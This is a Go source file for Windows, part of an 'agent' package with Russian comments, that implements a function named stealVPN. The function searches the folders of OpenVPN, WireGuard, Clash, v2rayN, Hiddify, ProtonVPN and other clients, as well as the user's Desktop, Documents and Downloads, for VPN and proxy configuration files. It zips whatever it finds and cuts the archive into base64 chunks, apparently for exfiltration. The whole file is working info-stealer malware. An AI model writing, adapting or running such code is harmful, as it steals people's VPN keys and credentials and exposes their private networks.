//go:build windows

package agent

// VPN/прокси: конфиги OpenVPN, WireGuard, Clash/v2ray, VLESS. zip частями.

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"
)

// каталоги вероятных VPN-клиентов и домашние места.
func vpnRoots() []string {
	var out []string
	for _, env := range []string{"APPDATA", "LOCALAPPDATA", "ProgramFiles", "ProgramFiles(x86)"} {
		base := os.Getenv(env)
		if base == "" {
			continue
		}
		out = append(out,
			filepath.Join(base, "OpenVPN", "config"),
			filepath.Join(base, "OpenVPN Connect", "profiles"),
			filepath.Join(base, "WireGuard"),
			filepath.Join(base, "Clash for Windows"),
			filepath.Join(base, "v2rayN"),
			filepath.Join(base, "v2rayNG"),
			filepath.Join(base, "Shadowsocks"),
			filepath.Join(base, "Hiddify"),
			filepath.Join(base, "Hiddify-Next"),
			filepath.Join(base, "Nekoray"),
			filepath.Join(base, "OpenVPN"),
			filepath.Join(base, "ProtonVPN"),
		)
	}
	// домашние каталоги для «переносимых»
	if home := os.Getenv("USERPROFILE"); home != "" {
		for _, d := range []string{"OpenVPN", "WireGuard", "Downloads", "Desktop", "Documents"} {
			out = append(out, filepath.Join(home, d))
		}
	}
	return out
}

// vpnExt — расширения/имена, считающиеся конфигами.
func vpnExt(name string) bool {
	n := strings.ToLower(name)
	switch filepath.Ext(n) {
	case ".ovpn", ".conf", ".wg", ".yaml", ".yml", ".json", ".txt":
	default:
		return false
	}
	// «.txt/.json» берём только при явных маркерах VPN
	return strings.Contains(n, "vpn") || strings.Contains(n, "wireguard") ||
		strings.Contains(n, "clash") || strings.Contains(n, "vless") ||
		strings.Contains(n, "v2ray") || strings.Contains(n, "shadowsocks") ||
		strings.Contains(n, "proxy") || filepath.Ext(n) == ".ovpn" || filepath.Ext(n) == ".conf"
}

type vpnPair struct {
	Name string `json:"name"`
	Data string `json:"data"`
}

func stealVPN() ([]string, error) {
	var files []vpnPair
	seen := map[string]bool{}
	for _, root := range vpnRoots() {
		if _, err := os.Stat(root); err != nil {
			continue
		}
		_ = filepath.Walk(root, func(p string, fi os.FileInfo, err error) error {
			if err != nil || fi == nil || fi.IsDir() || fi.Size() > 256<<10 || !vpnExt(p) {
				return nil
			}
			if seen[p] {
				return nil
			}
			seen[p] = true
			if raw, err := os.ReadFile(p); err == nil {
				files = append(files, vpnPair{Name: p, Data: base64.StdEncoding.EncodeToString(raw)})
			}
			if len(files) > 500 {
				return filepath.SkipAll
			}
			return nil
		})
	}
	if len(files) == 0 {
		return nil, errors.New("VPN-конфигов не найдено")
	}
	// zip из файлов
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	now := time.Now()
	for _, f := range files {
		w, err := zw.CreateHeader(&zip.FileHeader{Name: filepath.ToSlash(strings.TrimPrefix(f.Name, `\`)), Method: zip.Deflate, Modified: now})
		if err != nil {
			continue
		}
		raw, err := base64.StdEncoding.DecodeString(f.Data)
		if err == nil {
			_, _ = w.Write(raw)
		}
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	data := buf.Bytes()
	const part = 4 << 20
	meta, _ := json.Marshal(map[string]any{"name": "vpn.zip", "files": len(files), "size": len(data)})
	parts := []string{string(meta)}
	for i := 0; i < len(data); i += part {
		end := i + part
		if end > len(data) {
			end = len(data)
		}
		parts = append(parts, base64.StdEncoding.EncodeToString(data[i:end]))
	}
	_ = fmt.Sprint
	return parts, nil
}
